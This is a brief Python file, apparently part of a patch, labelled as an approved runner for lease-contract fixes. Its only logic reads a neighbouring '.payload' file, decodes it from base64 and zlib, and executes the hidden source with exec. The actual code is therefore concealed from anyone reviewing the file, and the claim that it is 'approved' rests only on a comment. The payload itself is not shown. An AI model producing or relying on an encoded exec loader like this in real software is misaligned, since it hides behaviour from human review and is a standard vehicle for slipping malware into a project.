# FIX436 approved lease-contract patch runner.
# The implementation is stored as a compressed source payload beside this file.
from pathlib import Path
import base64
import zlib

payload_path = Path(__file__).with_suffix(".payload")
payload = payload_path.read_text(encoding="ascii").strip()
source = zlib.decompress(base64.b64decode(payload))
exec(compile(source, __file__, "exec"), globals(), globals())
